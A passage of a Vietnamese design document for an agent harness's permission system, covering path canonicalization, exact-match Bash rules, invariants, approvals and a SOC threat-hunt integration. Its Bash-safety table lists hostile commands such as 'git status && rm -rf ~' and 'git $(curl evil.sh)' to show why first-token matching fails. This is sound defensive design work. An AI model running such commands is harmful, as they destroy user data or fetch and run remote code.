    abs = resolve(requestedPath, cwd)          # tương đối → tuyệt đối

    # ── đích TỒN TẠI ────────────────────────────────────────
    if exists(abs) and operation != "create":
        real = realpath(abs)
        return { operation, requestedPath, canonicalPath: real,
                 canonicalParentPath: realpath(dirname(real)) }

    # ── đích CHƯA TỒN TẠI (hoặc operation == "create") ──────
    #    ⭐ leo lên tới tổ tiên GẦN NHẤT TỒN TẠI
    ancestor = abs
    tail     = []
    while not exists(ancestor):
        tail.unshift(basename(ancestor))
        parent = dirname(ancestor)
        if parent == ancestor:
            throw CanonicalizationError("không có tổ tiên nào tồn tại")
        ancestor = parent

    if not isDirectory(ancestor):
        throw CanonicalizationError("tổ tiên không phải thư mục")

    realAncestor = realpath(ancestor)
    # ⭐ tái dựng đường dẫn còn lại, KHÔNG resolve phần chưa tồn tại
    reconstructed = join(realAncestor, ...tail)

    return { operation, requestedPath,
             canonicalPath: undefined,
             canonicalParentPath: realpath(dirname(reconstructed)) ?? realAncestor }
```

⭐⭐ **Điểm mấu chốt:** ta **chứng minh được** đích cuối cùng nằm dưới workspace root, **kể cả khi
nhiều tầng thư mục chưa tồn tại** — vì `realAncestor` đã resolve và `tail` là các thành phần
**tương đối, không chứa `..`** (đã bị `resolve()` loại bỏ ở bước đầu).

⚠️ **`tail` phải được kiểm tra không chứa `..` sau `resolve()`.** `resolve()` đã chuẩn hoá `..`
trên đường dẫn chưa tồn tại, nhưng nếu `tail` chứa `..` thì việc tái dựng sẽ phá biên. Thêm khẳng
định: **mọi phần tử của `tail` phải là tên thành phần hợp lệ**, không phải `.` hay `..`.

### 14.3 Kiểm tra thành viên — theo RANH GIỚI THÀNH PHẦN

```
isInside(childReal, rootReal):
    a = split(childReal, "/")
    b = split(rootReal, "/")
    return a.length > b.length and a[0..b.length-1] == b
```

⛔ **Không bao giờ so tiền tố chuỗi:**

```
/home/u/project2      KHÔNG nằm trong   /home/u/project
```

`"/home/u/project2".startsWith("/home/u/project")` == **true** — **sai**.

### 14.4 ⚠️ Hạn chế MVP: TOCTOU / đua symlink

Quy trình là **realpath → kiểm tra → thực thi**. Giữa bước kiểm tra và bước mở file có một khe
thời gian. Kẻ tấn công cục bộ có thể đổi symlink trong khe đó.

**Hạn chế được ghi nhận tường minh.** Lý do chấp nhận: harness chạy **một người dùng, cục bộ**,
trên cây nguồn của chính họ — không phải biên giới chống kẻ tấn công cục bộ.

**Giảm thiểu (DEFERRED):** `O_NOFOLLOW` + thao tác theo **file descriptor**, hoặc
`openat2(RESOLVE_BENEATH)` trên Linux.

⭐ **Không được im lặng về điều này.** Nếu sau này chạy đa người dùng, đây là **lỗ hổng đã biết**.

---

## 15. An toàn Bash

### 15.1 ⛔ Token đầu KHÔNG phải biên an toàn

| input | khớp ngây thơ nói | thực tế |
|---|---|---|
| `git status && rm -rf ~` | `git` ⇒ an toàn | **phá hoại** |
| `git $(curl evil.sh)` | `git` ⇒ an toàn | **thực thi từ xa** |
| `env X=Y git status` | `env` ⇒ lạ | thực ra là `git status` |
| `sh -c 'rm -rf /'` | `sh` ⇒ ??? | **phá hoại** |
| `git status > /etc/passwd` | `git` ⇒ an toàn | **ghi ngoài** |
| `` git `rm -rf /` `` | `git` ⇒ an toàn | **phá hoại** |

### 15.2 ✅ CHÍNH SÁCH MVP: **CHỈ LỆNH EXACT**

```
Rule Bash persist được ở v0.1:
    { kind: "exact", text: "<chuỗi lệnh nguyên văn đã chuẩn hoá>" }     ← DUY NHẤT
```

⛔ Không `argv-prefix` ở v0.1. ⛔ Không uỷ quyền theo token đầu. ⛔ Không glob thô. ⛔ Không tổng
quát hoá `git status` → `git *`.

### 15.3 ⭐ `shellSyntaxDetected` **KHÔNG** chặn uỷ quyền ở MVP

⚠️ **Thay đổi so với bản trước.** Bản trước biến `shellSyntaxDetected` thành điều kiện **cấm**
`argv-prefix`. Với chính sách exact-only, nó **không còn là blocker**:

| | bản trước | bản này |
|---|---|---|
| `argv-prefix` | cho phép khi `!shellSyntaxDetected` | ⛔ **không có ở v0.1** |
| `shellSyntaxDetected` | **chặn** uỷ quyền | chỉ là **thông tin**, không chặn |
| lệnh có `&&` | ASK | **ASK** (vì `exactText` khác — không khớp rule `exact`) |

⭐⭐ **Vì sao điều này đúng:** khớp `exact` **tự nó** đã an toàn với `&&`. `"git status && rm -rf ~"`
là một chuỗi **khác** `"git status"` ⇒ **không khớp**. Không cần phát hiện cú pháp shell để đạt
an toàn — `exactText` làm điều đó miễn phí.

⭐ `shellSyntaxDetected` **vẫn hữu ích** cho tương lai: tổng quát hoá an toàn (`git status` →
`git status <file>` không có metacharacter). Giữ trường, **không dùng cho uỷ quyền**.

### 15.4 `exactText` — chuẩn hoá tối thiểu

```
normalizeCommandText(text):
    trim hai đầu
    gộp khoảng trắng liên tiếp thành một
    ⛔ KHÔNG đổi dấu nháy, KHÔNG đổi thứ tự, KHÔNG bỏ token
```

⭐ **Chuẩn hoá tối thiểu.** Chuẩn hoá mạnh tay (bỏ nháy, sắp xếp) sẽ khiến hai lệnh **khác ngữ
nghĩa** khớp cùng một rule.

⭐ **Hệ quả đã biết:** `git  status` khớp `git status`; `git status -s` **không**. Đúng như mong muốn.

### 15.5 "Cho phép và nhớ" cho Bash — chọn **B** (lưu lệnh exact)

| phương án | mô tả | chọn? |
|---|---|---|
| A | tắt hoàn toàn trong MVP | |
| **B** | **lưu CHÍNH XÁC lệnh đầy đủ** | ⭐ **CHỌN** |

⭐⭐ **Điều kiện bắt buộc của B: người dùng phải THẤY TOÀN BỘ lệnh exact trước khi nó được lưu.**
Không cắt bớt, không rút gọn, không "…". Nếu lệnh dài, UI phải xuống dòng chứ **không** elide.

⚠️ **Lệnh chứa secret ⇒ KHÔNG có `suggestedRule`** (§13.1). Kiểm tra này chạy **trước** khi dựng
`suggestedRule`, không phải lúc ghi.

### 15.6 `pathPattern` KHÔNG áp cho Bash

✅ **Quyết định cũ O2 — ĐÃ GIẢI QUYẾT: KHÔNG.**

`pathPattern` **chỉ** áp cho tool có `FileResourceAccess` (§5.2):

| tool | có `FileResourceAccess`? |
|---|---|
| `Read` | ✅ |
| `Write` | ✅ |
| `Edit` | ✅ |
| `Glob` / `Grep` | ✅ (read, mức thư mục gốc) |
| `Bash` | ⛔ **KHÔNG** |

⛔ **Không được tuyên bố `pathPattern` bảo vệ được ghi file qua Bash.** Bash ghi được ở bất cứ đâu
qua ngữ nghĩa shell tuỳ ý. Bash xử lý **riêng** qua `CommandFacts`.

⭐ **Hệ quả:** một rule `{pathPattern:"<ws>/**"}` **sẽ không khớp** lần gọi `Bash`. Điều này **có
chủ đích** — nó ngăn người dùng viết rule trông-an-toàn-mà-không-phải.

---

## 16. Vòng đời

```mermaid
sequenceDiagram
    participant TR as ToolRuntime
    participant PC as PermissionCoordinator
    participant HC as HardConstraint
    participant PE as PermissionEngine
    participant AR as ApprovalResolver
    participant RS as RuleStore

    TR->>PC: evaluate(tool, rawInput, ctx)
    PC->>PC: 1. validateInput → frozen
    PC->>PC: 2. deriveFacts (adapter ĐÁNG TIN)
    PC->>PC: 3. canonicalize resources
    PC->>HC: 4. evaluate(facts, ctx)
    alt ràng buộc cứng DENY
        HC-->>PC: deny(reason)
        PC-->>TR: DENY — không hỏi được
    else pass
        PC->>PC: 5. permissionHint (nếu harness)
        PC->>PE: evaluate({facts, rules, hint})
        PE->>PE: allMatchingRules → selectWinner
        PE-->>PC: ALLOW / ASK / DENY
        PC-->>TR: outcome + prepared
    end

    alt ASK
        TR->>AR: resolve(ask, request, ctx)
        AR-->>TR: allow-once / allow-and-save / deny
        opt allow-and-save
            AR->>RS: add(rule)
        end
    end

    alt thực thi
        TR->>TR: execute(prepared.validatedInput)   %% ⭐ ĐÚNG input đã uỷ quyền (P9)
    else từ chối
        TR->>TR: ToolResult(isError: true, reason)
    end
```

⭐ **Chú ý mũi tên cuối:** `execute(prepared.validatedInput)` — **cùng một đối tượng** đã được
đánh giá quyền. Bất biến **P9**.

---

## 17. Lưu trữ

| loại | nơi ở | vòng đời | ghi được? |
|---|---|---|---|
| `PROFILE` | `PermissionProfile.rules` | theo phiên | không |
| `CLI` | dựng lúc khởi động | tiến trình | không |
| `SESSION` | `RuleStore` | theo phiên | ✅ từ `allow-and-save` |
| `PERSISTED` | `RuleStore` ← file cấu hình | **xuyên phiên** | ✅ từ `allow-and-save` |
| `BUILTIN` | mã nguồn | tiến trình | không |

⭐⭐ **Bất biến lưu trữ:** **chỉ `ApprovalResolution.allow-and-save` mới ghi được `RuleStore`.**
Engine không ghi; compiler không ghi. Một quyết định chính sách **không bao giờ** tự động trở
thành rule persist.

⚠️ **`suggestedRule` chứa secret ⇒ không được dựng** (§13.1), nên không có đường nào ghi secret
xuống đĩa.

---

## 18. Bất biến

| # | bất biến |
|---|---|
| **P1** | Không `execute` nào chạy mà không có `PermissionDecision` (và `ApprovalResolution` nếu `ask`) |
| **P2** | Mọi lỗi chuẩn bị/đánh giá ⇒ **DENY** (fail-closed) |
| **P3** | Ràng buộc cứng **không** rule nào ghi đè được |
| **P4** | Mọi quyết định có `reason` khác rỗng |
| **P5** | MVP **không bao giờ** tự động ghi ngoài `workspaceRootRealPath` — kể cả `trusted` |
| **P6** | Sự thật hệ thống tệp được chuẩn hoá **trước** khi khớp chính sách |
| **P7** | `selectWinner` là **hàm thuần, tất định** — không phụ thuộc thứ tự mảng |
| **P8** | `PermissionEngine` **không biết** profile/chế độ/tên tool nào |
| **P9** | **`AUTHORIZED INPUT == EXECUTED INPUT`** |
| **P10** | `ask` **không** hàm ý có rule persist được |
| **P11** | ⭐ **Sự tồn tại của đường dẫn KHÔNG ngụ ý đột biến**; `readOnly`/`toolName` không dùng cho logic an toàn |
| **P12** | `PermissionEngine` **không** tương tác người dùng, **không** I/O, **không** ném |
| **P13** | Không có ngôn ngữ vị từ tuỳ ý trong MVP |
| **P14** | ⭐ **Uỷ quyền Bash chỉ dựa trên khớp `exact` toàn chuỗi** — không token đầu, không glob thô |
| **P15** | ⭐ **Tool ngoài không có adapter đáng tin ⇒ mặc định thận trọng tối đa; hint của nó bị bỏ qua** |

---

## 19. Tính năng hoãn

| # | hoãn | vì sao | điều kiện xem lại |
|---|---|---|---|
| D1 | `InputAttenuation` | lệch uỷ quyền/thực thi (§4.3) | có vòng đánh giá lại bắt buộc |
| D2 | `inputPredicate` / ngôn ngữ chính sách | bề mặt tấn công (§8.3) | không có kế hoạch |
| D3 | `CommandMatcher.argv-prefix` | cần parser shell đáng tin (OD-4) | có parser |
| D4 | `CommandFacts.argv` | phụ thuộc D3 | có D3 |
| D5 | `EnvVariableBoundary` | chưa cần cho workflow C/C++/kernel | có tool đọc env |
| D6 | `NetworkEgressBoundary` | chưa cần cho workflow cục bộ | có tool gọi mạng |
| D7 | Mở file theo fd + `openat2` (chống TOCTOU) | một người dùng, cục bộ (§14.4) | chạy đa người dùng |
| D8 | Tự động nâng `ask` → `allow` sau N lần | hành vi ẩn, khó giải thích | có thiết kế tường minh |
| D9 | Rule theo regex | khớp ngây thơ đã đủ cho MVP | có ca dùng thật |
| D10 | Adapter tự động cho tool MCP | cần đặc tả MCP | có MCP |

---

## 20. Quyết định thiết kế mở

### 20.1 ĐÃ GIẢI QUYẾT

| # | câu hỏi cũ | giải quyết |
|---|---|---|
| **B1** | `describeTargetPath != null ⇒ file-write`? | ⛔ **SAI.** `Read` cũng có đích. Đột biến biểu diễn bằng `ResourceAccess.operation` (§5.1) |
| **B2** | `shellSyntaxDetected` có chặn uỷ quyền? | ⛔ **KHÔNG.** Chính sách exact-only tự an toàn (§15.3) |
| **B3** | `mutationKind` do ai gán? | **Không còn trường này.** Tool khai qua adapter đáng tin (§6) |
| **O1 cũ** | Bash dùng token đầu? | ⛔ **KHÔNG.** Chỉ khớp `exact` (§15.2) |
| **O2 cũ** | `pathPattern` bảo vệ Bash? | ⛔ **KHÔNG** (§15.6) |

### 20.2 CÒN MỞ THẬT SỰ

| # | câu hỏi | khuyến nghị | yêu cầu kiến trúc |
|---|---|---|---|
| **OD-4** | Có `argv-prefix` cho Bash persist không? | **Khuyến nghị: KHÔNG ở v0.1.** Cần parser shell đáng tin (D3). Phát hiện cú pháp theo danh sách ký tự **luôn** thiếu trường hợp (`$IFS`, `\` thoát, unicode) | Nếu thêm: **bắt buộc** từ chối khi `shellSyntaxDetected` |
| **OD-5** | Có profile `trusted` ở MVP không? | **Khuyến nghị: CÓ**, không mặc định, cần cờ tường minh. Cần cho CI/chạy tự động | ⛔ Không được bỏ qua ràng buộc cứng (P5) |
| **OD-6** | ⭐ Có giữ `RuleMatch.tool` không? | **Khuyến nghị: BỎ khỏi MVP.** Khớp theo `readOnlyOnly` chặt hơn và không hard-code tên (§8.5) | Nếu giữ: phải tường minh rằng nó **chỉ** dùng để hiển thị/chẩn đoán, không cho an toàn |
| **OD-7** | `AbortSignal` đã abort ⇒ DENY hay ném `AbortError`? | **Khuyến nghị: DENY** — giữ P12 (engine không ném) | Coordinator phải kiểm tra abort **trước** khi gọi engine |

---

## 21. Ma trận kiểm thử

Xem `design/permission-test-matrix.md` — **65 ca**, mỗi ca có **hành vi mong đợi** tường minh,
chia 8 nhóm:

| nhóm | số ca | ca then chốt |
|---|---|---|
| A. Hệ thống tệp | 12 | **A4** (file mới), **A7** (`/repo` vs `/repo-evil`) |
| B. Rule | 10 | **B5** (source), **B8** (hoà), **B10** (tất định) |
| C. Profile | 8 | **C8** (`trusted` không vượt ràng buộc cứng) |
| D. Bash | 10 | **D3** (`&&`), **D8** (env prefix) |
| E. Phê duyệt | 6 | **E3** (không rule gợi ý), **E6** (secret) |
| F. Lỗi | 8 | **F7** (fail-open) |
| **G. Hồi quy kiến trúc** | **11** | ⭐ **G1** (Read không phải writer), **G3** (create lồng nhau), **G4/G5** (tool ngoài), **G7** (engine thuần) |

⚠️ **Nhóm G là mới.** Mỗi ca ở đó khoá một bất biến kiến trúc cụ thể. Xem §21.1 của ma trận để biết
ca nào khoá bất biến nào.

---

## 22. Đánh giá sẵn sàng triển khai

| # | yêu cầu | đạt? | ghi chú |
|---|---|---|---|
| 1 | ⭐ Sự tồn tại của đường dẫn **không** ngụ ý đột biến | ✅ | §5.1 — `Read` ⇒ `filesystem/read` |
| 2 | ⭐ Đột biến biểu diễn **cấu trúc** trong `ResourceAccess` | ✅ | §5.2 |
| 3 | ⭐ An toàn cứng **không** tin metadata tool ngoài | ✅ | §6 — adapter do harness đăng ký; P15 |
| 4 | ⭐ `PermissionEngine` **không** I/O | ✅ | §11 — không `realpath`, không đọc đĩa |
| 5 | ⭐ `PermissionEngine` **không** tự validate/chuẩn hoá đường dẫn | ✅ | §12.1 — ở coordinator |
| 6 | ⭐ Đường dẫn create **lồng nhau, chưa tồn tại** được xử lý | ✅ | §14.2 — leo lên tổ tiên gần nhất |
| 7 | ⭐ Input uỷ quyền == input thực thi | ✅ | §12.1 `PreparedEvaluation`, §16, P9 |
| 8 | ⭐ Tool ngoài **fail thận trọng** khi thiếu adapter | ✅ | §6.3, §12.3, P15 |
| 9 | ⭐ Bash MVP **chỉ lệnh exact** | ✅ | §15.2, P14 |
| 10 | ⭐ Thứ tự ưu tiên source **tường minh** | ✅ | §9.2 |
| 11 | ⭐ Mọi ca hồi quy mới có **hành vi mong đợi** | ✅ | nhóm G — 11 ca |
| 12 | ⭐ `PERMISSIONS.md` và `TOOLS.md` **khớp** ở seam tích hợp | ✅ | §23 ↔ `TOOLS.md` §9 |
| 13 | `PermissionEngine` không biết `PermissionMode` | ✅ | P8 |
| 14 | Ràng buộc cứng chạy **trước** gợi ý tool và chính sách | ✅ | §12.1 bước 4 < bước 5 |
| 15 | Ngữ nghĩa `bypass` không vi phạm bất biến workspace | ✅ | §10.3 — `trusted`, P5 |
| 16 | `updatedInput` đã bị loại | ✅ | §4.3, P9 |
| 17 | ASK có thể không có rule persist | ✅ | §13.1, P10 |
| 18 | An toàn Bash không dùng token đầu / glob thô | ✅ | §15, P14 |
| 19 | `pathPattern` không dùng để bảo vệ ghi Bash | ✅ | §15.6 |
| 20 | Có `selectWinner` tất định | ✅ | §9.4 |
| 21 | `ApprovalResolver` tách riêng | ✅ | §13, P12 |
| 22 | Trường hợp tạo file mới đã xử lý | ✅ | §14.2 |
| 23 | Bất biến và pseudocode **khớp nhau** | ✅ | đã đối chiếu §11.1/§12.1 ↔ §18 |
| 24 | Ma trận kiểm thử bao gồm ca **phủ định** | ✅ | nhóm F + G |

### 22.1 ✅ KẾT LUẬN: **READY**

**24/24 ĐẠT.** Ba blocker của bản trước (B1, B2, B3) đã được **đóng**, không phải hoãn:

| blocker cũ | cách đóng |
|---|---|
| **B1** — hook `describeTargetPath` chưa có trong `TOOLS.md` | ⛔ **Thiết kế đó bị bỏ.** Thay bằng `ResourceAccess` (§5) + `TrustedToolPermissionAdapter` (§6). `TOOLS.md` §9 định nghĩa seam |
| **B2** — `shellSyntaxDetected` chưa chốt | ✅ **Đóng bằng cách gỡ khỏi đường uỷ quyền.** Exact-only tự an toàn (§15.3); trường vẫn giữ cho tương lai |
| **B3** — `mutationKind` do ai gán | ✅ **Đóng bằng cách xoá trường.** `operation` trong `FileResourceAccess` là nguồn sự thật (§5.1) |

⚠️ **Còn 1 phụ thuộc ngoài để triển khai thật:**
`TOOLS.md` §9 phải được **đọc như một phần của hợp đồng này** — seam `RegisteredTool` là bắt buộc,
không phải tuỳ chọn. Đã ghi ở cả hai tài liệu.

---

## 23. Seam tích hợp với `TOOLS.md`

⭐ **Nguồn chuẩn tắc duy nhất:** `design/TOOLS.md` §9. Tóm tắt để đối chiếu:

```
ToolRegistry
    └── register(descriptor: ToolDescriptor, permission: TrustedToolPermissionAdapter)
                                                    ⭐ do HARNESS cấp

interface RegisteredTool { descriptor; permission }

TrustedToolPermissionAdapter
    ├── deriveFacts(validatedInput, ctx): Promise<PermissionFacts>   ⭐ bắt buộc
    └── permissionHint?(validatedInput, facts): TrustedPermissionHint  ⭐ tuỳ chọn
```

⛔ **`ToolDescriptor` KHÔNG chứa trường suy luận an toàn.** Không `describeTargetPath`, không
`describeCommand`, không `mutationKind`, không `readOnly` dùng cho quyết định.

⭐⭐ **Đây là ranh giới tin cậy, viết ra thành hợp đồng:** tool cung cấp **hành vi**; harness cung
cấp **sự thật quyền**. Một tool không thể tự nâng quyền cho chính nó — kể cả tool do harness viết,
vì sự thật đến từ adapter **tách rời** khỏi descriptor.

---

## 24. Tích hợp SOC Agent Hunt — runtime hiện hành

> **Trạng thái:** implemented for the SOC Hunt MVP. Cơ chế `splunk-search` và `requiresApproval` đã có;
> durable web approval, profile `soc-hunt` và cutover của `HuntController` đã
> hoàn thành. Chi tiết triển khai ở `docs/SOC-HUNT-IMPLEMENTATION-PLAN.md`.

### 24.1 Không thay đổi nguyên tắc mechanism/policy

`PermissionEngine` không được biết run id, HTTP, UI, Splunk MCP, DeepSeek hoặc
checkpoint. Tích hợp SOC thêm policy data, durable effect adapter và orchestration
ở ngoài engine; không thêm nhánh `if (socHunt)` vào engine.

```text
ThreatHuntActionExecutor
  → ToolRuntime.prepare
  → PermissionCoordinator
  → PermissionEngine
       ├─ allow → ToolRuntime.executePrepared
       ├─ deny  → audit + controller replan/stop
       └─ ask   → ApprovalStore + checkpoint + SUSPENDED
                    ↓ SOC decision
                  prepare lại + verify digest
                    ↓
                  executePrepared | supersede
```

### 24.2 Profile `soc-hunt`

Profile mới là dữ liệu. Ngữ nghĩa mục tiêu:

| Resource facts | Decision |
|---|---|
| không có Splunk resource, read-only knowledge | ALLOW |
| `splunk-search(metadata)` | ALLOW |
| `splunk-search(aggregate)` trong plan scope đã duyệt | ALLOW |
| `splunk-search(evidence)` | ASK |
| aggregate ngoài scope hoặc mở rộng lookback/index | ASK |
| forbidden SPL command / hard constraint failure | DENY |
| filesystem/process capability | DENY trong hunt registry/profile |

`operation` và risk được dẫn xuất từ `splunk-search` resource, không từ
`toolName`. `requiresApproval` làm evidence rơi vào ASK dù là read-only; action
executor so sánh index set với plan scope đã duyệt và tạo approval
`scope-expansion` khi lệch. Cả hai nhánh đều có test precedence/digest riêng.

### 24.3 Hai pha thực thi

`ToolRuntime.executeAll()` tiếp tục giải quyết ASK bằng resolver cho terminal.
Web dùng API hai pha hiện hành:

```ts
type PreparedToolExecution =
  | { kind: "ready"; prepared: PreparedEvaluation; requestDigest: string }
  | { kind: "denied"; result: ToolResultBlock }
  | { kind: "approval-required"; prepared: PreparedEvaluation; requestDigest: string }

interface ToolRuntime {
  prepare(toolUse: ToolUseBlock, lookup: RegistryLookup): Promise<PreparedToolExecution>
  executePrepared(
    prepared: ReadyOrApprovalRequired,
    context: ToolContext,
    approval?: ToolApprovalGrant,
  ): Promise<ToolResultBlock>
}
```

Tên type có thể thay đổi khi code, nhưng các bất biến không thay đổi:

- prepare không thực thi capability;
- input dùng cho execute phải được validate/derive facts lại sau restart;
- digest phải bao phủ input, facts, guarded SPL, scope và budget;
- mismatch tạo approval mới, không “cố dùng” grant cũ;
- hard constraint và DENY không thể được approval override;
- compatibility wrapper của CLI vẫn bảo đảm mỗi executed `tool_use` có đúng một
  `tool_result`.

### 24.4 Approval artifact bền vững

Approval permission không phải proposal review. Nó có `approvalId`, `runId`,
`stepId`, `runRevision`, exact scope, exact guarded SPL nếu có, risk flags,
budget, `requestDigest`, expiry và một quyết định bất biến gồm operator, thời gian,
comment. Chỉ `ApprovalStore` được ghi artifact này.

Không persist `AskDecision` trần rồi tự dựng lại nội dung UI từ state mới. UI phải
review đúng snapshot mà digest đại diện. Secret và raw result không được nằm trong
artifact.

### 24.5 Thứ tự với QueryGuard

Permission và QueryGuard là hai kiểm tra độc lập. Với query được compose trong
tool, runtime phải có guarded SPL trước khi SOC duyệt exact evidence request:

```text
typed intent
  → validate/compose
  → QueryGuard allow/rewrite/deny
  → derive final permission facts + risk from guarded SPL
  → allow/ask/deny
  → MCP execute
```

Nếu implementation cần permission sơ bộ trước compose để tránh công việc thừa,
đó chỉ là preflight; quyết định cuối và approval digest vẫn phải dựa trên query
sau rewrite. Guard `DENY` kết thúc trước approval.

### 24.6 Audit ordering

Đối với mọi Splunk execution, EventStore phải chứng minh được thứ tự:

```text
query.guarded
permission.decided (và approval.requested/decided nếu ASK)
query.started
query.completed | query.failed
analysis.updated
```

Source/integration test phải thất bại nếu MCP transport có caller mới không tạo
permission và guard event tương ứng.
